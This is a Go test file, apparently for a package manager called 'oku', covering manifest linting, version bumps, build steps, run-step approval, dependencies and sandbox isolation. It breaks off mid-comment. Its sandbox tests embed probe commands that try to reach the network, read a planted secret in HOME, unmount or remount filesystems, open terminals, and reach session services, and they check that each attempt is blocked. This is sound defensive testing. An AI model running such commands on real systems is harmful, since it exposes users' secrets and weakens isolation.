source = { git = "https://example.com/tool", tag = "{{version}}" }

[[build.step]]
run = "make PREFIX={{prefix}} -j{{jobs}} DEP={{dep.z-lib.prefix}}"
when = { os = "linux" }

[[build.step]]
run = "nmake"
when = { os = "windows" }
shell = "cmd"

[[build.step]]
install = { bin = ["tool"] }
`, digest)

	cases := map[string]struct{ from, to, want string }{
		"an unknown key": {
			`relocatable = true`,
			`relocateable = true`,
			"unknown key package.relocateable",
		},
		"a step with no type key": {
			`install = { bin = ["tool"] }`,
			`env = { A = "b" }`,
			"needs one of run",
		},
		"a step with two type keys": {
			`shell = "cmd"`,
			"shell = \"cmd\"\nvendor = \"go\"",
			"run and vendor",
		},
		"a run step reachable on windows": {
			"when = { os = \"linux\" }\n\n[[build.step]]\nrun = \"nmake\"",
			"\n[[build.step]]\nrun = \"nmake\"",
			"can run on Windows",
		},
		"an unknown template variable": {
			`{{arch}}`,
			`{{cpu}}`,
			"unknown template variable {{cpu}}",
		},
		"an artifact with no output keys": {
			`bin = ["tool"]` + "\n\n[build]",
			"\n[build]",
			"at least one of bin",
		},
		"a completions key that is no shell": {
			`bin = ["tool"]` + "\n\n[build]",
			`bin = ["tool"]` + "\ncompletions = { fsh = \"tool.fish\" }\n\n[build]",
			"completions: unknown key fsh",
		},
		"an unknown variable in an install step's bin table": {
			`install = { bin = ["tool"] }`,
			`install = { bin = [{ name = "tool", run = "{{prefix}}/{{nope}}/tool" }] }`,
			`install.bin "tool": unknown template variable {{nope}}`,
		},
	}

	write := func(name, body string) string {
		path := filepath.Join(m.fixtures, name+".toml")
		must(t, os.WriteFile(path, []byte(body), 0o644))

		return path
	}

	if out, err := m.run(t, "", "manifest", "lint", write("valid", valid)); err != nil {
		t.Fatalf("lint rejected a valid manifest: %v\n%s", err, out)
	}

	for name, c := range cases {
		if !strings.Contains(valid, c.from) {
			t.Fatalf("%s: the valid manifest lacks %q", name, c.from)
		}

		out, err := m.run(
			t,
			"",
			"manifest",
			"lint",
			write("broken", strings.Replace(valid, c.from, c.to, 1)),
		)
		if err == nil || !strings.Contains(out, c.want) {
			t.Errorf("lint accepted %s, or did not say %q: %v\n%s", name, c.want, err, out)
		}
	}
}

func TestB29ManifestBumpMovesVersionAndChecksums(t *testing.T) {
	m := newMachine(t)
	server := newReleaseServer(t, "v1.0.0", "v1.1.0")
	m.opts.GitHubAPI = server.URL + "/api"

	_, oldSum := m.archive(t, "tool-1.0.0", map[string]string{"tool": "#!/bin/sh\necho 1.0.0\n"})
	_, newSum := m.archive(t, "tool-1.1.0", map[string]string{"tool": "#!/bin/sh\necho 1.1.0\n"})

	path := filepath.Join(m.fixtures, "tool.toml")
	must(t, os.WriteFile(path, []byte(fmt.Sprintf(
		"# my tool\n[package]\nname = \"tool\"\n[version]\nvalue = \"1.0.0\"\n"+
			"[[artifact]]\nurl = \"file://%s/tool-{{version}}.tar.gz\"\nsha256 = %q\nbin = [\"tool\"]\n",
		m.fixtures, oldSum,
	)), 0o644))

	out, err := m.run(
		t,
		"",
		"manifest",
		"bump",
		path,
		"--repo",
		"owner/tool",
		"--strip-prefix",
		"v",
	)
	if err != nil {
		t.Fatalf("bump: %v\n%s", err, out)
	}

	bumped, err := os.ReadFile(path)
	must(t, err)

	for _, want := range []string{"# my tool", `value = "1.1.0"`, newSum} {
		if !strings.Contains(string(bumped), want) {
			t.Fatalf("the bumped manifest lacks %q:\n%s", want, bumped)
		}
	}

	_, err = m.run(t, "", "add", path)
	must(t, err)

	if got := m.toolOutput(t); got != "1.1.0" {
		t.Fatalf("the bumped manifest installs %s", got)
	}

	out, err = m.run(t, "", "manifest", "bump", path, "--repo", "owner/tool", "--strip-prefix", "v")
	must(t, err)

	if !strings.Contains(out, "already at 1.1.0") {
		t.Fatalf("a second bump:\n%s", out)
	}

	// --to moves to a version that is not the newest.
	out, err = m.run(t, "", "manifest", "bump", path, "--repo", "owner/tool", "--strip-prefix", "v", "--to", "1.0.0")
	if err != nil {
		t.Fatalf("bump --to: %v\n%s", err, out)
	}

	bumped, err = os.ReadFile(path)
	must(t, err)

	if !strings.Contains(string(bumped), `value = "1.0.0"`) || !strings.Contains(string(bumped), oldSum) {
		t.Fatalf("bump --to 1.0.0 wrote:\n%s", bumped)
	}

	// A manifest that discovers its versions has no version to rewrite.
	discovers := filepath.Join(m.fixtures, "discovers.toml")
	must(t, os.WriteFile(discovers, []byte(fmt.Sprintf(
		"[package]\nname = \"tool\"\n[version]\nfrom = \"github-releases\"\nrepo = \"owner/tool\"\nstrip_prefix = \"v\"\n"+
			"[[artifact]]\nurl = \"file://%s/tool-{{version}}.tar.gz\"\nbin = [\"tool\"]\n",
		m.fixtures,
	)), 0o644))

	if _, err := m.run(t, "", "manifest", "bump", discovers, "--repo", "owner/tool"); err == nil ||
		!strings.Contains(err.Error(), "nothing to bump") {
		t.Fatalf("want bump refused for a manifest that discovers its versions, got %v", err)
	}
}

func TestB119ManifestBumpReadsReleasesFromAGitLabRef(t *testing.T) {
	m := newMachine(t)

	_, oldSum := m.archive(t, "tool-1.0.0", map[string]string{"tool": "#!/bin/sh\necho 1.0.0\n"})
	_, newSum := m.archive(t, "tool-1.1.0", map[string]string{"tool": "#!/bin/sh\necho 1.1.0\n"})

	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.EscapedPath() != "/api/v4/projects/group%2Fsub%2Ftool/releases" {
			http.NotFound(w, r)

			return
		}

		_, _ = w.Write([]byte(`[{"tag_name": "v1.1.0"}, {"tag_name": "v1.0.0"}]`))
	}))
	t.Cleanup(server.Close)

	target, err := url.Parse(server.URL)
	must(t, err)

	client := http.DefaultClient.Transport
	http.DefaultClient.Transport = rewriteHost{host: "gitlab.com", server: target}

	t.Cleanup(func() { http.DefaultClient.Transport = client })

	path := filepath.Join(m.fixtures, "tool.toml")
	must(t, os.WriteFile(path, []byte(fmt.Sprintf(
		"[package]\nname = \"tool\"\n[version]\nvalue = \"1.0.0\"\n"+
			"[[artifact]]\nurl = \"file://%s/tool-{{version}}.tar.gz\"\nsha256 = %q\nbin = [\"tool\"]\n",
		m.fixtures, oldSum,
	)), 0o644))

	out, err := m.run(
		t, "", "manifest", "bump", path, "--repo", "gitlab:group/sub/tool", "--strip-prefix", "v",
	)
	if err != nil {
		t.Fatalf("bump: %v\n%s", err, out)
	}

	bumped, err := os.ReadFile(path)
	must(t, err)

	for _, want := range []string{`value = "1.1.0"`, newSum} {
		if !strings.Contains(string(bumped), want) {
			t.Fatalf("the bumped manifest lacks %q:\n%s", want, bumped)
		}
	}
}

// buildManifest writes a manifest for "tool" that has a prebuilt artifact
// printing "prebuilt" and a [build] made of steps. extra goes into [build].
func (m machine) buildManifest(t *testing.T, withArtifact bool, extra, steps string) string {
	t.Helper()

	artifact := ""

	if withArtifact {
		archive, sum := m.archive(
			t,
			"prebuilt",
			map[string]string{"tool": "#!/bin/sh\necho prebuilt\n"},
		)
		artifact = fmt.Sprintf(
			"[[artifact]]\nurl = \"file://%s\"\nsha256 = %q\nbin = [\"tool\"]\n",
			archive,
			sum,
		)
	}

	path := filepath.Join(m.fixtures, "built.toml")
	must(t, os.WriteFile(path, []byte(
		"[package]\nname = \"tool\"\n[version]\nvalue = \"1.0.0\"\n"+artifact+
			"[build]\n"+extra+"\n"+steps,
	), 0o644))

	return path
}

const (
	writeTool   = "[[build.step]]\nrun = \"printf '#!/bin/sh\\\\necho built {{version}}\\\\n' > tool\"\nshell = \"sh\"\n"
	installTool = "[[build.step]]\ninstall = { bin = [\"tool\"] }\n"
)

func yes() *bool {
	v := true

	return &v
}

func TestB35BuildRunsStepsInOrderAndFromSourceForcesIt(t *testing.T) {
	m := newMachine(t)
	ref := m.buildManifest(t, true, `needs = ["sh"]`, writeTool+installTool)

	_, err := m.run(t, "", "add", ref)
	must(t, err)

	if got := m.toolOutput(t); got != "prebuilt" {
		t.Fatalf("add used %q, want the prebuilt artifact", got)
	}

	out, err := m.run(t, "", "add", ref, "--from-source", "--yes")
	if err != nil {
		t.Fatalf("add --from-source: %v\n%s", err, out)
	}

	if got := m.toolOutput(t); got != "built 1.0.0" {
		t.Fatalf("add --from-source installed %q", got)
	}

	// The lock remembers the strategy, so a new machine builds too.
	must(t, removeAll(m.data))

	_, err = m.run(t, "", "sync", "--yes")
	must(t, err)

	if got := m.toolOutput(t); got != "built 1.0.0" {
		t.Fatalf("sync installed %q, want the build", got)
	}

	noArtifact := m.buildManifest(t, false, "", writeTool+installTool)

	_, err = m.run(t, "", "add", noArtifact, "--yes")
	must(t, err)

	if got := m.toolOutput(t); got != "built 1.0.0" {
		t.Fatalf("a manifest with no artifact installed %q", got)
	}
}

func TestB552FromSourceInTheListBuildsEveryVersionOnEveryLockPlatform(t *testing.T) {
	m := newMachine(t)
	ref := m.buildManifest(t, true, `needs = ["sh"]`, writeTool+installTool)

	if out, err := m.run(t, "", "add", ref, "--from-source", "--yes"); err != nil {
		t.Fatalf("add --from-source: %v\n%s", err, out)
	}

	listPath := filepath.Join(m.config, "oku.toml")

	own, err := os.ReadFile(listPath)
	must(t, err)

	if !strings.Contains(string(own), "from_source = true") {
		t.Fatalf("add --from-source did not write from_source to oku.toml:\n%s", own)
	}

	data, err := os.ReadFile(ref)
	must(t, err)
	must(t, os.WriteFile(ref, []byte(strings.Replace(string(data), `"1.0.0"`, `"1.1.0"`, 1)), 0o644))

	if out, err := m.run(t, "", "update", "--yes"); err != nil {
		t.Fatalf("update: %v\n%s", err, out)
	}

	if got := m.toolOutput(t); got != "built 1.1.0" {
		t.Fatalf("update installed %q, want the build of 1.1.0", got)
	}

	// The other platforms of [lock] get a build pin, though the artifact fits.
	other := otherPlatform()
	must(t, os.WriteFile(listPath, append([]byte(fmt.Sprintf("[lock]\nplatforms = [%q]\n\n", other)), own...), 0o644))

	if out, err := m.run(t, "", "sync", "--yes"); err != nil {
		t.Fatalf("sync: %v\n%s", err, out)
	}

	locked, err := os.ReadFile(filepath.Join(m.config, "oku.lock"))
	must(t, err)

	_, entry, _ := strings.Cut(string(locked), "platform."+other.String()+"]")
	if !strings.Contains(entry, "strategy = 'build'") {
		t.Fatalf("oku.lock does not pin a build for %s:\n%s", other, locked)
	}

	// oku refuses a platform that the [build] leaves out, and pins no download for it.
	host := platform.Host()
	narrow := m.buildManifest(t, true, fmt.Sprintf("needs = [\"sh\"]\nwhen = { os = %q }", host.OS), writeTool+installTool)
	must(t, os.Rename(narrow, ref))

	_, err = m.run(t, "", "update", "--yes")
	if err == nil || !strings.Contains(err.Error(), "leaves out "+other.String()) {
		t.Fatalf("want an error that names %s, got %v", other, err)
	}
}

func TestB36MissingNeedsToolFailsBeforeAnyStep(t *testing.T) {
	m := newMachine(t)
	marker := filepath.Join(m.fixtures, "ran")
	ref := m.buildManifest(t, false, `needs = ["sh", "no-such-tool-xyz"]`,
		fmt.Sprintf("[[build.step]]\nrun = \"touch %s\"\nshell = \"sh\"\n", marker)+installTool)

	_, err := m.run(t, "", "add", ref, "--yes")
	if err == nil || !strings.Contains(err.Error(), "no-such-tool-xyz") {
		t.Fatalf("want an error naming the missing tool, got %v", err)
	}

	if exists(marker) {
		t.Fatal("a step ran before the needs check")
	}
}

func TestB41RunStepsNeedApprovalOncePerManifestHash(t *testing.T) {
	m := newMachine(t)
	m.opts.Interactive = yes()

	ref := m.buildManifest(t, false, "", writeTool+installTool)

	out, err := m.run(t, "n\n", "add", ref)
	if err == nil || !strings.Contains(out, "printf") {
		t.Fatalf("want the commands shown and the build refused, got %v\n%s", err, out)
	}

	if len(m.storeEntries(t)) != 0 {
		t.Fatal("something was built without approval")
	}

	out, err = m.run(t, "y\n", "add", ref)
	if err != nil {
		t.Fatalf("add after approving: %v\n%s", err, out)
	}

	must(t, removeAll(filepath.Join(m.data, "store")))
	must(t, removeAll(filepath.Join(m.data, "profiles")))

	out, err = m.run(t, "", "add", ref)
	if err != nil || strings.Contains(out, "[y/N]") {
		t.Fatalf("the same manifest hash was asked twice: %v\n%s", err, out)
	}

	body, err := os.ReadFile(ref)
	must(t, err)
	must(t, os.WriteFile(ref, append(body, []byte("\n# changed\n")...), 0o644))

	out, _ = m.run(t, "n\n", "add", ref)
	if !strings.Contains(out, "[y/N]") {
		t.Fatalf("a changed manifest was not asked again:\n%s", out)
	}
}

func TestB535TheApprovalListsTheCommandsOfEveryPlatform(t *testing.T) {
	m := newMachine(t)
	m.opts.Interactive = yes()

	elsewhere := "[[build.step]]\nrun = \"echo only-on-windows\"\nshell = \"sh\"\nwhen = { os = \"windows\" }\n"
	ref := m.buildManifest(t, false, "", writeTool+elsewhere+installTool)

	out, _ := m.run(t, "n\n", "add", ref)
	if !strings.Contains(out, "only-on-windows") {
		t.Fatalf("the approval left out a command of another platform:\n%s", out)
	}
}

func TestB42NonInteractiveRunsRefuseUnapprovedStepsUnlessYes(t *testing.T) {
	m := newMachine(t)
	ref := m.buildManifest(t, false, "", writeTool+installTool)

	_, err := m.run(t, "y\n", "add", ref)
	if err == nil || !strings.Contains(err.Error(), "--yes") {
		t.Fatalf("want a refusal that names --yes, got %v", err)
	}

	if _, err := m.run(t, "", "add", ref, "--yes"); err != nil {
		t.Fatalf("add --yes: %v", err)
	}
}

func TestB43StepWithNonMatchingWhenIsSkipped(t *testing.T) {
	m := newMachine(t)
	ref := m.buildManifest(
		t,
		false,
		"",
		"[[build.step]]\nrun = \"exit 7\"\nshell = \"sh\"\nwhen = { os = \"plan9\" }\n"+writeTool+installTool,
	)

	if out, err := m.run(t, "", "add", ref, "--yes"); err != nil {
		t.Fatalf("a step for another OS ran: %v\n%s", err, out)
	}
}

func TestB44FailingStepAbortsAndLeavesStoreAndProfileUnchanged(t *testing.T) {
	m := newMachine(t)
	good := m.namedManifest(t, "good", "good", "good")

	_, err := m.run(t, "", "add", good)
	must(t, err)

	before := m.storeEntries(t)
	generation, err := os.Readlink(m.profile())
	must(t, err)

	ref := m.buildManifest(
		t,
		false,
		"",
		writeTool+"[[build.step]]\nrun = \"echo compiler exploded; exit 3\"\nshell = \"sh\"\n"+installTool,
	)

	_, err = m.run(t, "", "add", ref, "--yes")
	if err == nil || !strings.Contains(err.Error(), "build.step[1]") ||
		!strings.Contains(err.Error(), "compiler exploded") {
		t.Fatalf("want the step index and its output, got %v", err)
	}

	after, err := os.Readlink(m.profile())
	must(t, err)

	if got := m.storeEntries(t); !slices.Equal(got, before) || after != generation {
		t.Fatalf("store %v or generation %s changed", got, after)
	}
}

// dataDep writes a discovered-version package "data" whose build installs
// share/data.txt holding its version.
func (m machine) dataDep(t *testing.T) string {
	t.Helper()

	path := filepath.Join(m.fixtures, "data.toml")
	must(t, os.WriteFile(path, []byte(
		"[package]\nname = \"data\"\n"+
			"[version]\nfrom = \"github-releases\"\nrepo = \"owner/tool\"\nstrip_prefix = \"v\"\n"+
			"[build]\n[[build.step]]\nrun = \"echo {{version}} > data.txt\"\nshell = \"sh\"\n"+
			"[[build.step]]\ninstall = { share = [\"data.txt\"], bin = [\"data.txt\"] }\n",
	), 0o644))

	return path
}

// dataUser writes a package whose program prints the data dep's file, read at
// build time from {{dep.data.prefix}}.
func (m machine) dataUser(t *testing.T, name, constraint string) string {
	t.Helper()

	path := filepath.Join(m.fixtures, name+".toml")
	must(t, os.WriteFile(path, []byte(fmt.Sprintf(
		"[package]\nname = %q\n[version]\nvalue = \"1.0.0\"\n"+
			"[build]\ndeps = [{ ref = \"./data.toml\", version = %q }]\n"+
			"[[build.step]]\nrun = \"printf '#!/bin/sh\\\\ncat %%s\\\\n' {{dep.data.prefix}}/share/data.txt > %s\"\nshell = \"sh\"\n"+
			"[[build.step]]\ninstall = { bin = [%q] }\n",
		name, constraint, name, name,
	)), 0o644))

	return path
}

func (m machine) output(t *testing.T, bin string) string {
	t.Helper()

	out, err := exec.Command(m.profile("bin", bin)).Output()
	must(t, err)

	return strings.TrimSpace(string(out))
}

func TestB37BuildFindsDepHeadersAndLibrariesAndTheResultRunsAnywhere(t *testing.T) {
	if _, err := exec.LookPath("cc"); err != nil {
		t.Skip("needs a C compiler")
	}

	m := newMachine(t)

	shared := "cc -shared -fPIC -o libgreet.so greet.c"
	if runtime.GOOS == "darwin" {
		shared = "cc -dynamiclib -o libgreet.dylib -install_name {{prefix}}/lib/libgreet.dylib greet.c"
	}

	libFile := map[string]string{"darwin": "libgreet.dylib"}[runtime.GOOS]
	if libFile == "" {
		libFile = "libgreet.so"
	}

	must(t, os.WriteFile(filepath.Join(m.fixtures, "greet.toml"), []byte(fmt.Sprintf(`[package]
name = "greet"
[version]
value = "1.0.0"
[build]
needs = ["cc"]
[[build.step]]
run = """
printf 'const char *greet(void);\\n' > greet.h
printf 'const char *greet(void) { return "hello from libgreet"; }\\n' > greet.c
printf 'Name: greet\\nVersion: 1.0.0\\nDescription: d\\nLibs: -lgreet\\n' > greet.pc
%s
"""
shell = "sh"
[[build.step]]
install = { lib = [%q], include = ["greet.h"] }
[[build.step]]
copy = { from = "greet.pc", to = "lib/pkgconfig/greet.pc" }
`, shared, libFile)), 0o644))

	app := filepath.Join(m.fixtures, "app.toml")
	must(t, os.WriteFile(app, []byte(`[package]
name = "app"
[version]
value = "1.0.0"
[build]
needs = ["cc"]
deps = ["./greet.toml"]
[[build.step]]
run = """
printf '#include <stdio.h>\\n#include <greet.h>\\nint main(void) { puts(greet()); return 0; }\\n' > main.c
test -f "${PKG_CONFIG_PATH%%:*}/greet.pc"
cc -o app main.c -lgreet
"""
shell = "sh"
[[build.step]]
install = { bin = ["app"] }
`), 0o644))

	out, err := m.run(t, "", "add", app, "--yes")
	if err != nil {
		t.Fatalf("add: %v\n%s", err, out)
	}

	cmd := exec.Command(m.profile("bin", "app"))
	cmd.Dir = t.TempDir()
	cmd.Env = []string{}

	got, err := cmd.CombinedOutput()
	if err != nil || strings.TrimSpace(string(got)) != "hello from libgreet" {
		t.Fatalf("app from another directory: %v\n%s", err, got)
	}
}

func TestUpdateLooksUpADepThatPackagesShareOnce(t *testing.T) {
	m := newMachine(t)
	server := newReleaseServer(t, "v1.0.0")
	m.opts.GitHubAPI = server.URL + "/api"

	m.dataDep(t)

	for _, name := range []string{"first", "second"} {
		_, err := m.run(t, "", "add", m.dataUser(t, name, ""), "--yes")
		must(t, err)
	}

	out, err := m.run(t, "", "update", "--yes")
	if err != nil {
		t.Fatalf("update: %v\n%s", err, out)
	}

	if got := strings.Count(out, "looking up the versions of owner/tool"); got != 1 {
		t.Fatalf("update looked up the shared dep %d times:\n%s", got, out)
	}
}

func TestB38DepsStayOutOfTheProfileAndWhyNamesTheirUsers(t *testing.T) {
	m := newMachine(t)
	server := newReleaseServer(t, "v1.0.0")
	m.opts.GitHubAPI = server.URL + "/api"

	m.dataDep(t)

	_, err := m.run(t, "", "add", m.dataUser(t, "reader", ""), "--yes")
	must(t, err)

	if exists(m.profile("bin", "data.txt")) {
		t.Fatal("the dep's bin is linked into the profile")
	}

	out, err := m.run(t, "", "list")
	must(t, err)

	if strings.Contains(out, "data ") {
		t.Fatalf("list shows the dep:\n%s", out)
	}

	out, err = m.run(t, "", "why", "data")
	must(t, err)

	if !strings.Contains(out, "data 1.0.0 is needed by reader") {
		t.Fatalf("why data:\n%s", out)
	}

	if _, err := m.run(t, "", "why", "nothing"); err == nil {
		t.Fatal("why succeeded for a package nothing uses")
	}

	// gc keeps a dep that a generation's package still uses.
	_, err = m.run(t, "", "gc")
	must(t, err)

	if got := m.output(t, "reader"); got != "1.0.0" {
		t.Fatalf("reader after gc printed %q", got)
	}
}

func TestB39TwoPackagesUseDifferentVersionsOfOneDep(t *testing.T) {
	m := newMachine(t)
	server := newReleaseServer(t, "v1.0.0", "v2.0.0")
	m.opts.GitHubAPI = server.URL + "/api"

	m.dataDep(t)

	for _, ref := range []string{m.dataUser(t, "old", "<2"), m.dataUser(t, "new", ">=2")} {
		if out, err := m.run(t, "", "add", ref, "--yes"); err != nil {
			t.Fatalf("add %s: %v\n%s", ref, err, out)
		}
	}

	if old, latest := m.output(t, "old"), m.output(t, "new"); old != "1.0.0" || latest != "2.0.0" {
		t.Fatalf("old uses %s and new uses %s", old, latest)
	}

	// A new machine gets the same two dep versions from the lock.
	server.tags = append(server.tags, "v1.5.0", "v3.0.0")

	must(t, removeAll(m.data))

	_, err := m.run(t, "", "sync", "--yes")
	must(t, err)

	if old, latest := m.output(t, "old"), m.output(t, "new"); old != "1.0.0" || latest != "2.0.0" {
		t.Fatalf("after sync old uses %s and new uses %s", old, latest)
	}
}

func TestB40UnsatisfiableDepConstraintNamesItAndTheVersionsFound(t *testing.T) {
	m := newMachine(t)
	server := newReleaseServer(t, "v1.0.0", "v2.0.0")
	m.opts.GitHubAPI = server.URL + "/api"

	m.dataDep(t)

	_, err := m.run(t, "", "add", m.dataUser(t, "picky", ">=9"), "--yes")
	if err == nil {
		t.Fatal("add succeeded with a constraint nothing satisfies")
	}

	for _, want := range []string{">=9", "2.0.0", "1.0.0"} {
		if !strings.Contains(err.Error(), want) {
			t.Fatalf("error lacks %q: %v", want, err)
		}
	}
}

// probeManifest writes a package whose build tries to fetch url and to read
// secret, and installs what it learned as share/probe.txt.
func (m machine) probeManifest(t *testing.T, url, secret string, network bool) string {
	t.Helper()

	path := filepath.Join(m.fixtures, "probe.toml")
	must(t, os.WriteFile(path, []byte(fmt.Sprintf(`[package]
name = "probe"
[version]
value = "1.0.0"
[build]
needs = ["curl"]
[[build.step]]
run = """
curl -sf -m 5 -o /dev/null %s && echo network=open > probe.txt || echo network=blocked > probe.txt
cat %s >/dev/null 2>&1 && echo home=readable >> probe.txt || echo home=hidden >> probe.txt
env | cut -d= -f1 | sort | tr '\\n' ' ' >> probe.txt
"""
shell = "sh"
network = %t
env = { EXTRA = "1" }
[[build.step]]
install = { share = ["probe.txt"] }
`, url, secret, network)), 0o644))

	return path
}

func (m machine) probeResult(t *testing.T) string {
	t.Helper()

	body, err := os.ReadFile(m.profile("share", "probe.txt"))
	must(t, err)

	return string(body)
}

func sandboxedMachine(t *testing.T) (machine, string, string) {
	t.Helper()

	// In CI the variable is set and the test fails instead of skipping.
	if ok, why := sandbox.Available(); !ok {
		if os.Getenv("OKU_TEST_REQUIRE_SANDBOX") != "" {
			t.Fatal("no sandbox on this host: " + why)
		}

		t.Skip("no sandbox on this host: " + why)
	}

	if _, err := exec.LookPath("curl"); err != nil {
		t.Skip("needs curl")
	}

	m := newMachine(t)

	home := t.TempDir()
	t.Setenv("HOME", home)

	secret := filepath.Join(home, "secret.txt")
	must(t, os.WriteFile(secret, []byte("hunter2"), 0o600))

	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		_, _ = w.Write([]byte("ok"))
	}))
	t.Cleanup(server.Close)

	return m, server.URL, secret
}

func TestB50RunStepCannotReachTheNetworkOrReadHome(t *testing.T) {
	m, url, secret := sandboxedMachine(t)

	out, err := m.run(t, "", "add", m.probeManifest(t, url, secret, false), "--yes")
	if err != nil {
		t.Fatalf("add: %v\n%s", err, out)
	}

	got := m.probeResult(t)
	if !strings.Contains(got, "network=blocked") || !strings.Contains(got, "home=hidden") {
		t.Fatalf("the run step saw:\n%s", got)
	}

	if strings.Contains(out, "without the sandbox") {
		t.Fatalf("oku reported an unsandboxed build:\n%s", out)
	}
}

func TestB523RunStepCannotUndoTheSandboxMounts(t *testing.T) {
	if runtime.GOOS != "linux" {
		t.Skip("the sandbox mounts are Linux's")
	}

	m, _, secret := sandboxedMachine(t)
	home := filepath.Dir(secret)

	path := filepath.Join(m.fixtures, "undo.toml")
	must(t, os.WriteFile(path, []byte(fmt.Sprintf(`[package]
name = "undo"
[version]
value = "1.0.0"
[build]
[[build.step]]
run = """
umount -l %[1]s 2>/dev/null || true; umount -l /tmp 2>/dev/null || true
cat %[2]s >/dev/null 2>&1 && echo home=readable > probe.txt || echo home=hidden > probe.txt
mount -o remount,rw / 2>/dev/null && echo root=writable >> probe.txt || echo root=readonly >> probe.txt
echo uid=$(id -u) >> probe.txt
"""
shell = "sh"
[[build.step]]
install = { share = ["probe.txt"] }
`, home, secret)), 0o644))

	out, err := m.run(t, "", "add", path, "--yes")
	if err != nil {
		t.Fatalf("add: %v\n%s", err, out)
	}

	got := m.probeResult(t)
	for _, want := range []string{"home=hidden", "root=readonly", fmt.Sprintf("uid=%d", os.Getuid())} {
		if !strings.Contains(got, want) {
			t.Fatalf("the run step saw %q, want %s", got, want)
		}
	}
}

func TestB248RunStepCannotWriteOutsideItsBuild(t *testing.T) {
	m, _, _ := sandboxedMachine(t)

	// The store holds another package, and the fixtures are a directory outside
	// home that the user can write to.
	_, err := m.run(t, "", "add", m.manifest(t, "other", map[string]string{"other": script}, `bin = ["other"]`))
	must(t, err)

	var other string

	for _, entry := range m.storeEntries(t) {
		if strings.HasPrefix(entry, "other-") {
			other = filepath.Join(m.data, "store", entry, "pkg", "other")
		}
	}

	path := filepath.Join(m.fixtures, "writer.toml")
	must(t, os.WriteFile(path, []byte(fmt.Sprintf(`[package]
name = "writer"
[version]
value = "1.0.0"
[build]
[[build.step]]
run = """
echo changed > %[1]s 2>/dev/null && echo store=written > probe.txt || echo store=kept > probe.txt
touch %[2]s/planted 2>/dev/null && echo outside=written >> probe.txt || echo outside=kept >> probe.txt
echo inside > $TMPDIR/scratch && echo tmp=written >> probe.txt
"""
shell = "sh"
[[build.step]]
install = { share = ["probe.txt"] }
`, other, m.fixtures)), 0o644))

	out, err := m.run(t, "", "add", path, "--yes")
	if err != nil {
		t.Fatalf("add: %v\n%s", err, out)
	}

	got := m.probeResult(t)
	for _, want := range []string{"store=kept", "outside=kept", "tmp=written"} {
		if !strings.Contains(got, want) {
			t.Fatalf("the run step saw %q, want %s", got, want)
		}
	}

	if exists(filepath.Join(m.fixtures, "planted")) {
		t.Fatal("a run step created a file outside its build")
	}
}

func TestB249RunStepCannotAskTheSessionToStartAProgram(t *testing.T) {
	m, _, _ := sandboxedMachine(t)

	// Each probe works outside the sandbox. On Linux /run/user holds the sockets
	// of the user's D-Bus and systemd.
	probe := `ls -A /run/user 2>/dev/null | grep -q . && echo session=visible > probe.txt || echo session=hidden > probe.txt`
	if runtime.GOOS == "darwin" {
		probe = `/bin/launchctl print-disabled gui/$(id -u) >/dev/null 2>&1 && echo launchctl=ran > probe.txt || echo launchctl=blocked > probe.txt
/usr/bin/open -g -j -a Calculator >/dev/null 2>&1 && echo open=ran >> probe.txt || echo open=blocked >> probe.txt`
	}

	path := filepath.Join(m.fixtures, "asker.toml")
	must(t, os.WriteFile(path, []byte(fmt.Sprintf(`[package]
name = "asker"
[version]
value = "1.0.0"
[build]
[[build.step]]
run = """
%s
"""
shell = "sh"
[[build.step]]
install = { share = ["probe.txt"] }
`, probe)), 0o644))

	out, err := m.run(t, "", "add", path, "--yes")
	if err != nil {
		t.Fatalf("add: %v\n%s", err, out)
	}

	if got := m.probeResult(t); strings.Contains(got, "ran") || strings.Contains(got, "visible") {
		t.Fatalf("the run step reached the session: %q", got)
	}
}

func TestB406RunStepCannotReachTheUsersTerminalsPreferencesOrTempDir(t *testing.T) {
	realHome, err := os.UserHomeDir()
	must(t, err)

	m, _, _ := sandboxedMachine(t)

	var probe string

	switch runtime.GOOS {
	case "darwin":
		out, err := exec.Command("getconf", "DARWIN_USER_TEMP_DIR").Output()
		must(t, err)

		secret := filepath.Join(strings.TrimSpace(string(out)), "oku-probe-"+filepath.Base(t.TempDir()))
		must(t, os.WriteFile(secret, []byte("hunter2"), 0o600))
		t.Cleanup(func() { os.Remove(secret) })

		// defaults keeps a domain under the real home whatever HOME says, so that
		// is the home the sandbox must hide. The domain is the user's own, since
		// the global domain also merges a system-wide file outside home.
		t.Setenv("HOME", realHome)

		domain := "dev.oku.okulivetest." + filepath.Base(t.TempDir())
		must(t, exec.Command("defaults", "write", domain, "secret", "hunter2").Run())
		t.Cleanup(func() {
			// defaults delete empties the domain and leaves its file.
			_ = exec.Command("defaults", "delete", domain).Run()
			os.Remove(filepath.Join(realHome, "Library", "Preferences", domain+".plist"))
		})

		if err := exec.Command("defaults", "read", domain, "secret").Run(); err != nil {
			t.Skip("defaults cannot read back what it wrote here either")
		}

		// Each terminal window of the user's is a /dev/ttys device. The step must
		// not open one, or it could read what the user types.
		terminal := openTerminal(t)

		probe = fmt.Sprintf(`cat %q >/dev/null 2>&1 && echo temp=readable > probe.txt || echo temp=hidden > probe.txt
defaults read %s secret >/dev/null 2>&1 && echo prefs=readable >> probe.txt || echo prefs=hidden >> probe.txt
(exec 3<%q) 2>/dev/null && echo tty=readable >> probe.txt || echo tty=hidden >> probe.txt`,
			secret, domain, terminal)
	case "linux":
		// Opening /dev/ptmx gives this process a terminal under /dev/pts.
		terminal, err := os.OpenFile("/dev/ptmx", os.O_RDWR, 0)
		if err != nil {
			t.Skip("no /dev/ptmx: " + err.Error())
		}

		t.Cleanup(func() { terminal.Close() })

		probe = `ls -A /dev/pts | grep -v '^ptmx$' | grep -q . && echo pts=visible > probe.txt || echo pts=hidden > probe.txt`
	}

	path := filepath.Join(m.fixtures, "peeker.toml")
	must(t, os.WriteFile(path, []byte(fmt.Sprintf(`[package]
name = "peeker"
[version]
value = "1.0.0"
[build]
[[build.step]]
run = """
%s
"""
shell = "sh"
[[build.step]]
install = { share = ["probe.txt"] }
`, probe)), 0o644))

	out, err := m.run(t, "", "add", path, "--yes")
	if err != nil {
		t.Fatalf("add: %v\n%s", err, out)
	}

	if got := m.probeResult(t); strings.Contains(got, "readable") || strings.Contains(got, "visible") {
		t.Fatalf("the run step reached what it should not: %q", got)
	}
}

func TestB493RunStepCannotReachTheUsersSockets(t *testing.T) {
	m, _, _ := sandboxedMachine(t)

	// ssh-agent keeps its socket in the shared temporary directory, and Docker
